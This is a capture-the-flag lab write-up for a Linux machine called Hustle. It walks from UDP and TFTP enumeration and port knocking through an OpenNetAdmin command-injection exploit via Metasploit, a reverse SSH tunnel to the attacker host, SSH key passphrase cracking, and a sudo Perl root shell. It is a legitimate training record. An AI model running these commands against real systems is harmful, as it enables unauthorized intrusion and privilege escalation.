# HUSTLE – Cybersecurity Lab

## 📌 Overview

Hustle is a hands-on Linux penetration testing lab focused on network enumeration, UDP service discovery, TFTP enumeration, port knocking, web application exploitation, SSH tunneling, Linux privilege enumeration, and privilege escalation through misconfigured sudo permissions.

The objective was to identify exposed UDP services, retrieve and analyze a configuration file, discover a hidden port-knocking sequence, gain initial access through an OpenNetAdmin vulnerability, identify an internal SSH service, extract and crack an SSH private key passphrase, establish SSH access as the chris user, investigate sudo privileges, and obtain root access.

## 🎯 Objectives

- Identify network protocols and available services.
- Perform UDP port scanning and service enumeration.
- Enumerate the TFTP service and retrieve configuration files.
- Analyze Brainfuck code to identify hidden information.
- Discover and execute a port-knocking sequence.
- Identify the OpenNetAdmin web application and its version.
- Exploit an unauthenticated command injection vulnerability.
- Obtain initial access to the target system.
- Enumerate locally running services and identify loopback-only SSH.
- Configure SSH remote port forwarding.
- Perform Linux privilege enumeration using LinPEAS.
- Discover SSH private keys and associated usernames.
- Extract SSH private key hashes using ssh2john.
- Crack the SSH key passphrase using John the Ripper.
- Establish SSH access as the chris user.
- Identify misconfigured sudo permissions.
- Perform privilege escalation using Perl.
- Obtain root access and retrieve the final flag.

## 🖥️ Lab Information

| Detail | Information |
|---|---|
| Machine Name | Hustle |
| Hostname | Hustle |
| Target IP | 10.0.0.162 |
| Operating System | Linux |
| Domain | N/A |
| SSH Username | chris |
| SSH Key Passphrase | passw0rd |
| Initial Access | OpenNetAdmin Command Injection |
| External UDP Services | 68, 69 |
| Web Service | HTTP (Port 80, after port knocking) |
| Internal Service | SSH (127.0.0.1:22) |
| Forwarded SSH Port | 222 |
| Privilege Escalation | Sudo Misconfiguration – Perl |
| Final Access | Root |

## 🛠️ Tools Used

- Nmap – Network and port scanning
- TFTP – File retrieval from the TFTP service
- Brainfuck – Configuration file analysis
- Knock – Port-knocking sequence execution
- OpenNetAdmin – Web application enumeration
- Metasploit Framework – Exploitation of command injection
- Python3 – Interactive TTY shell upgrade and HTTP file transfer
- Netstat – Local service enumeration
- SSH – Remote system access
- SSH Port Forwarding – Accessing internal SSH services
- LinPEAS – Linux privilege enumeration
- ssh2john – SSH private key hash extraction
- John the Ripper – SSH passphrase cracking
- Perl – Privilege escalation analysis
- Linux Commands – User and system enumeration

## 🔍 Methodology

### 1. Network Enumeration – Nmap

Started with a network protocol scan to identify available protocols on the target.

```bash
nmap -sO 10.0.0.162
```

The scan identified ICMP and UDP as open protocols, while TCP and other protocols were closed or filtered.

Performed a UDP scan against the top 100 ports:

```bash
nmap -sU 10.0.0.162 --top-port 100
```

Important findings:

| Port | Service | State |
|---|---|---|
| 68/UDP | DHCP Client | Open/Filtered |
| 69/UDP | TFTP | Open/Filtered |

Port 69 was identified as an interesting service for further enumeration.

### 2. TFTP Enumeration

Enumerated the TFTP service using an Nmap NSE script:

```bash
sudo nmap -sU -p 69 --script tftp-enum 10.0.0.162
```

Finding:

- Discovered a file named `config.txt`.
- Identified TFTP as a potential source of configuration information.

Connected to the TFTP service:

```bash
tftp 10.0.0.162
```

Retrieved the configuration file:

```bash
get config.txt
```

### 3. Brainfuck Code Analysis

Read the downloaded configuration file:

```bash
cat config.txt
```

The file contained a sequence of symbols rather than readable text.

Further analysis revealed that the content was written in Brainfuck, an esoteric programming language.

Used an AI tool to trace the Brainfuck program and determine its output.

Program output:

```text
700080009000
```

Dividing the output into groups revealed the following sequence:

```text
7000 8000 9000
```

This was identified as a port-knocking sequence.

### 4. Port Knocking

Executed the discovered port-knocking sequence against the target:

```bash
knock 10.0.0.162 7000 8000 9000
```

After completing the sequence, performed another TCP port scan:

```bash
nmap -Pn -p- --min-rate 1000 10.0.0.162
```

Finding:

- TCP port 80 became accessible.
- The target exposed an HTTP web application after successful port knocking.

### 5. Web Application Enumeration

Accessed the web application through the browser:

```text
http://10.0.0.162
```

The webpage was identified as OpenNetAdmin.

Further enumeration identified the application directory:

```text
/ona/
```

Accessed the application:

```text
http://10.0.0.162/ona/
```

Identified application version:

```text
OpenNetAdmin 18.1.1
```

The identified version was associated with an unauthenticated command injection vulnerability.

### 6. Exploitation – Metasploit Framework

Searched the Metasploit Framework for a suitable OpenNetAdmin exploit.

Identified the following module:

```text
exploit/unix/webapp/opennetadmin_ping_cmd_injection
```

Selected the module:

```bash
msfconsole
```

```text
search opennetadmin
use exploit/unix/webapp/opennetadmin_ping_cmd_injection
```

Configured the required target and callback options, including:

- LHOST – Attacker machine IP
- RHOSTS – Target IP
- TARGETURI – OpenNetAdmin application path

Executed the exploit in the authorized lab environment.

Finding:

- Successfully exploited the OpenNetAdmin command injection vulnerability.
- Obtained a Meterpreter session on the target.
- Gained initial shell access as the web server user.

### 7. Shell Access and TTY Upgrade

Converted the Meterpreter session into a regular shell:

```bash
shell
```

Upgraded the shell to a fully interactive TTY using Python:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Configured the terminal:

```bash
export TERM=xterm
```

This provided a more interactive shell for further enumeration.

### 8. Internal Service Enumeration

Enumerated locally running services on the compromised target:

```bash
netstat -tulnp
```

Finding:

- Identified an SSH service listening on the loopback interface.
- SSH was bound to `127.0.0.1:22`.
- The internal SSH service was not directly accessible through the target's external network interface.

This indicated that SSH port forwarding could be used to access the internal service.

### 9. SSH Remote Port Forwarding

Configured SSH remote port forwarding from the compromised target to the Kali machine.

Executed the following command from the target:

```bash
ssh -R 222:127.0.0.1:22 kali@10.0.0.68
```

Here:

- `222` – Port exposed on the Kali machine.
- `127.0.0.1:22` – Internal SSH service on the target.
- `10.0.0.68` – Kali machine IP.

After establishing the connection, the internal SSH service became accessible through port 222 on Kali.

Verified the forwarded port:

```bash
nmap 127.0.0.1
```

Finding:

- Port 22 – SSH
- Port 222 – Forwarded internal SSH service

### 10. Linux Privilege Enumeration – LinPEAS

Used LinPEAS to identify possible privilege escalation opportunities.

Transferred `linpeas.sh` to the target and provided execute permissions:

```bash
chmod +x linpeas.sh
```

Executed the script:

```bash
./linpeas.sh
```

Finding:

- Discovered the username `chris`.
- Identified an SSH private key belonging to the chris user.
- Located the private key in the user's SSH directory.

The private key was copied to the Kali machine for further analysis.

### 11. SSH Private Key Analysis

Inspected the extracted SSH private key.

Used the following command to verify whether the key required a passphrase:

```bash
ssh-keygen -y -f chris
```

Finding:

- The SSH private key was protected by a passphrase.
- A valid passphrase was required to authenticate as chris.

### 12. SSH Passphrase Hash Extraction – ssh2john

Used ssh2john to extract the private key hash:

```bash
ssh2john chris > chris_hash.txt
```

The extracted hash was saved in:

```text
chris_hash.txt
```

This hash was used for authorized password auditing.

### 13. SSH Passphrase Cracking – John the Ripper

Used John the Ripper with the RockYou wordlist:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt chris_hash.txt
```

Finding:

Successfully recovered the SSH private key passphrase:

```text
passw0rd
```

The recovered passphrase allowed the private key to be used for SSH authentication.

### 14. SSH Authentication as chris

Used the extracted private key and recovered passphrase to establish an SSH connection through the forwarded port.

```bash
ssh -i chris -p 222 chris@10.0.0.162
```

Successfully obtained SSH access as:

```text
chris
```

### 15. Sudo Privilege Enumeration

Investigated the sudo privileges available to the chris user:

```bash
sudo -l
```

Finding:

The chris user was permitted to execute the following command with root privileges without requiring a password:

```text
(root) NOPASSWD: /usr/bin/perl
```

This identified a potentially dangerous sudo misconfiguration because Perl can execute system commands.

### 16. Privilege Escalation Using Perl

Analyzed the security impact of unrestricted root-level Perl execution.

Executed the following command:

```bash
sudo perl -e 'exec "/bin/sh"'
```

The command spawned a shell with root privileges.

### 17. Root Access Verification

Verified the effective user identity:

```bash
whoami
```

Output:

```text
root
```

Successfully obtained root-level access to the Hustle machine.

### 18. Final Flag Discovery

Navigated to the root user's directory:

```bash
cd /root
```

Listed the available files:

```bash
ls
```

Retrieved the final flag:

```bash
cat flag.txt
```

**Final Flag:**

```text
1ac4675fcb6b7c806b8b678b16da12cd
```

The final flag was successfully retrieved.

## 📸 Screenshots

Recommended evidence to include in the GitHub repository:

1. Nmap protocol scan using `-sO`.
2. UDP port scan showing ports 68 and 69.
3. TFTP service enumeration.
4. TFTP connection and `config.txt` retrieval.
5. Brainfuck code inside `config.txt`.
6. Brainfuck program output showing the port-knocking sequence.
7. Successful port-knocking execution.
8. Nmap scan showing port 80 accessible.
9. Initial OpenNetAdmin webpage.
10. OpenNetAdmin `/ona/` login page.
11. OpenNetAdmin version identification (18.1.1).
12. Metasploit module selection and configuration.
13. Successful Meterpreter session.
14. Shell access and Python TTY upgrade.
15. Netstat output showing loopback SSH.
16. SSH remote port forwarding configuration.
17. Nmap scan showing forwarded port 222.
18. LinPEAS execution.
19. LinPEAS output showing the chris username and SSH private key.
20. Extracted SSH private key.
21. ssh-keygen passphrase verification.
22. ssh2john hash extraction.
23. John the Ripper passphrase recovery.
24. Successful SSH authentication as chris.
25. Sudo privilege enumeration.
26. Perl privilege escalation.
27. Root access verification.
28. Final flag discovery.

## 📚 Key Skills Demonstrated

- Network Protocol Enumeration
- UDP Port Scanning
- TFTP Service Enumeration
- Configuration File Analysis
- Brainfuck Code Analysis
- Port Knocking
- Firewall and Network Access Analysis
- Web Application Enumeration
- OpenNetAdmin Vulnerability Identification
- Metasploit Framework
- Unauthenticated Command Injection
- Meterpreter Session Management
- Linux Shell Enumeration
- Python TTY Upgrade
- Netstat Service Enumeration
- SSH Remote Port Forwarding
- Internal Service Access
- LinPEAS Privilege Enumeration
- SSH Private Key Discovery
- ssh2john
- John the Ripper
- SSH Authentication
- Sudo Permission Analysis
- Perl Privilege Escalation
- Linux Root Access Verification
- Security Documentation

## ⚠️ Security Findings

| Finding | Security Impact |
|---|---|
| Exposed TFTP service | May allow unauthorized retrieval of sensitive configuration files. |
| Information disclosure through configuration file | Reveals information that can expose internal network services. |
| Port-knocking sequence discovery | Allows access to a service protected by the sequence. |
| Vulnerable OpenNetAdmin 18.1.1 | Unauthenticated command injection may result in remote code execution. |
| Internal SSH service exposure through forwarding | Provides access to an internal service after initial system compromise. |
| Exposed SSH private key | May allow unauthorized account access if the key is compromised. |
| Weak SSH key passphrase | Allows offline passphrase recovery through password auditing. |
| Unrestricted sudo access to Perl | May allow privilege escalation to root. |

## ⚠️ Disclaimer

This project was performed in a controlled cybersecurity training environment for educational purposes.

All security testing should be conducted only on systems you own or have explicit authorization to assess.

## 👨‍💻 Author

**Kiran Ginjupalli**

Aspiring Cybersecurity Professional | VAPT | Linux Security
